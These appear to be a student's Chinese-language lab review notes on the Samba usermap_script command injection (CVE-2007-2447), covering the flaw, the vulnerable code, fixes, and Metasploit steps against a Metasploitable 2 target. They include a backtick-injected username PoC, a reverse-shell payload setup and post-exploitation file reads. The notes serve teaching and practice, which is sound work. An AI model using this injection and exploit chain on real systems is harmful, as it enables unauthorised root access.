---
published: 2026-12-04
title: Samba漏洞
tags:
  - 上课
category: 渗透测试
---
**Samba `usermap_script` 命令注入（CVE-2007-2447）复习笔记**
## 漏洞档案

| 项目 | 内容 |
|---|---|
| **CVE 编号** | CVE-2007-2447 |
| **漏洞类型** | 命令注入（CWE-77 / CWE-78） |
| **影响组件** | Samba `smbd` 中的 MS-RPC 处理逻辑 |
| **影响版本** | Samba 3.0.0 – 3.0.25rc3（含） |
| **攻击前提** | 未认证路径要求 `smb.conf` 中启用了 `username map script`（**非默认**）；认证路径涉及远程打印机/文件共享管理脚本 |
| **默认端口** | 445/tcp（SMB over TCP），部分场景也涉及 139/tcp |
| **利用后果** | 以 `smbd` 进程权限执行任意命令；在 Metasploitable 2 等典型环境中直接获得 **root shell** |
| **Metasploit 模块** | `exploit/multi/samba/usermap_script` |
| **修复版本** | Samba **3.0.25** 及之后版本；3.0.24 可打补丁 |


## 二、原理：一行代码的“病根”

漏洞出在 `source/lib/username.c` 的 username map 逻辑中。Samba 把用户名直接格式化进 shell 命令字符串：

```c
pstr_sprintf( command, "%s \"%s\"", cmd, user );
ret = smbrun(command, &fd);
```

`smbrun()` 最终执行的是：

```c
execl("/bin/sh", "sh", "-c", cmd, NULL);
```



也就是说，`user` 变量来自客户端提供的用户名，**没有被转义或过滤**，就被交给了 `/bin/sh -c`。只要用户名中包含 shell 元字符（反引号、`$()`、`;`、`|` 等），就能跳出“用户名”的语境，让 shell 执行额外命令。

官方公告原话是：“**Unescaped user input parameters are passed as arguments to `/bin/sh` allowing for remote command execution**”。

**最简 PoC**（在登录/认证时把用户名替换为）：

```
"/=`nohup mkdir /tmp/foo`"
```

反引号内的命令会在 Samba 服务端执行。


## 三、两条攻击路径的区分

这条漏洞有**两个层次**，考试中容易被混为一谈：

| 路径 | 是否需要认证 | 触发点 | 备注 |
|---|---|---|---|
| **未认证路径** | **不需要** | `SamrChangePassword()` 配合 `username map script` | 最经典的利用方式；Metasploit 模块默认打的就是这条路径 |
| **认证路径** | 需要有效会话 | 远程打印机管理 / 文件共享管理相关的 MS-RPC 脚本 | 危害同样严重，但前提是攻击者已有凭据 |

**关键理解**：漏洞的“根”是**不安全的 shell 命令构造**，`username map script` 只是被最先公开、也最容易被未认证利用的入口。即使禁用了 `username map script`，如果仍有外部脚本被 `smbd` 以 shell 方式调用且参数可控，同类风险依然存在。


## 四、复现步骤（Metasploit / Metasploitable 2 标准流程）

以下流程适用于**期末实验/靶机环境**，核心模块固定，参数按实际 IP 替换。

**环境假设**

- 攻击机：Kali Linux（`LHOST` = 攻击机 IP）
- 靶机：Metasploitable 2，Samba 3.0.20，开启 445/tcp（`RHOST` = 靶机 IP）

**Step 1：启动 Metasploit**

```bash
msfconsole
```



**Step 2：加载模块**

```bash
use exploit/multi/samba/usermap_script
```



**Step 3：查看并选择 Payload**

```bash
show payloads
set payload cmd/unix/reverse
```

反向 shell 在多数实验环境中更稳定，也能绕过简单的出站防火墙限制。

**Step 4：设置参数**

```bash
set RHOSTS <靶机IP>
set LHOST <攻击机IP>
set RPORT 445        # 默认通常已是 445，可省略
show options          # 确认必填项无遗漏
```



**Step 5：执行**

```bash
exploit
# 或 run
```

成功后应获得一个**命令 shell 会话**。

**Step 6：验证权限与后渗透**

```bash
whoami
id
hostname
uname -a
```

在 Metasploitable 2 的默认配置下，返回的通常是 **`root`**。后续可按实验要求读取 flag 或指定文件：

```bash
cat /root/root.txt
cat /home/<user>/user.txt
```



## 五、考前速记卡片

> **CVE-2007-2447 = Samba 用户名 → 没过滤 → 进 `/bin/sh` → 反引号里的命令被执行。**
>
> - 版本：3.0.0–3.0.25rc3
> - 未认证前提：`username map script` 被启用
> - MSF：`exploit/multi/samba/usermap_script`
> - Payload：`cmd/unix/reverse`
> - 修复：**升 3.0.25** / **删 username map script** / **封 445**
> - 易错：漏洞**不只**在 `username map script`；认证后的打印机/共享管理脚本同样存在命令注入。